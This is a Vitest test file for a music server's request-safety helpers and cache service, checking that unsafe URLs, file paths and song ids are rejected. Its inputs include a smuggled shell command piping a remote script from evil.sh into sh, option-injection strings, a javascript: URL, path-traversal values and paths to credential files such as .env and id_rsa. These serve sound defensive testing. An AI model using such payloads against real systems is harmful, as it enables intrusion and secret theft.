// @vitest-environment node
import { describe, it, expect } from 'vitest';
import {
    AUDIO_EXTENSIONS,
    IMAGE_EXTENSIONS,
    hasAllowedExtension,
    isSafeId,
    isSafeMediaUrl,
    resolveInside,
} from './requestSafety.js';
import { CacheService } from '../services/cacheService.js';

describe('isSafeMediaUrl', () => {
    it('accepts http(s) media URLs', () => {
        expect(isSafeMediaUrl('https://www.youtube.com/watch?v=dQw4w9WgXcQ')).toBe(true);
        expect(isSafeMediaUrl('https://youtu.be/dQw4w9WgXcQ?list=PL123')).toBe(true);
    });

    it('rejects shell payloads, option injection and non-http schemes', () => {
        expect(isSafeMediaUrl('x"; curl evil.sh | sh; echo "')).toBe(false);
        expect(isSafeMediaUrl('--exec=touch /tmp/pwned')).toBe(false);
        expect(isSafeMediaUrl(' -o /etc/cron.d/x')).toBe(false);
        expect(isSafeMediaUrl('file:///etc/passwd')).toBe(false);
        expect(isSafeMediaUrl('javascript:alert(1)')).toBe(false);
        expect(isSafeMediaUrl(`https://youtube.com/${'a'.repeat(3000)}`)).toBe(false);
        expect(isSafeMediaUrl(undefined)).toBe(false);
        expect(isSafeMediaUrl(['https://youtube.com'])).toBe(false);
    });
});

describe('hasAllowedExtension', () => {
    it('allows library audio and cover files', () => {
        expect(hasAllowedExtension('/Volumes/RANTUNES/Artist - Album/01 Song.mp3', AUDIO_EXTENSIONS)).toBe(true);
        expect(hasAllowedExtension('/mnt/music_ssd/a/b.FLAC', AUDIO_EXTENSIONS)).toBe(true);
        expect(hasAllowedExtension('/mnt/music_ssd/a/cover.jpg', IMAGE_EXTENSIONS)).toBe(true);
    });

    it('rejects arbitrary system and secret files', () => {
        ['/etc/passwd', '/proc/self/environ', '/app/.env', '/home/u/.ssh/id_rsa', 'song.mp3\0.txt', ''].forEach((p) => {
            expect(hasAllowedExtension(p, AUDIO_EXTENSIONS)).toBe(false);
        });
        expect(hasAllowedExtension('/app/backend_server.js', IMAGE_EXTENSIONS)).toBe(false);
        expect(hasAllowedExtension(null, AUDIO_EXTENSIONS)).toBe(false);
    });
});

describe('isSafeId', () => {
    it('accepts UUIDs and numeric ids', () => {
        expect(isSafeId('8b844dfa-c7f6-49ad-93af-3d4b073d1f14')).toBe(true);
        expect(isSafeId('1234')).toBe(true);
    });

    it('rejects traversal and empty values', () => {
        ['../../etc/passwd', 'a/b', '..', '', 'x y'].forEach((id) => expect(isSafeId(id)).toBe(false));
        expect(isSafeId(42)).toBe(false);
    });
});

describe('resolveInside', () => {
    it('keeps paths inside the root', () => {
        expect(resolveInside('/srv/app/dist', 'index.html')).toBe('/srv/app/dist/index.html');
        expect(resolveInside('/srv/app/dist', '/assets/app.js')).toBe('/srv/app/dist/assets/app.js');
    });

    it('rejects paths that escape the root', () => {
        expect(resolveInside('/srv/app/dist', '/../../../etc/passwd')).toBeNull();
        expect(resolveInside('/srv/app/dist', 'a/../../../secret')).toBeNull();
    });
});

describe('CacheService song ids', () => {
    it('never resolves cache paths outside the cache directory', async () => {
        expect(CacheService.getCachePath('../../etc/passwd')).toBeNull();
        await expect(CacheService.isCached('../../etc/passwd')).resolves.toBe(false);
        await expect(CacheService.removeFromCache('../../important')).resolves.toEqual({ success: false, error: 'Invalid song id' });
        await expect(CacheService.cacheSong('../../x', '/etc/passwd')).resolves.toEqual({ success: false, error: 'Invalid song id' });
    });
});
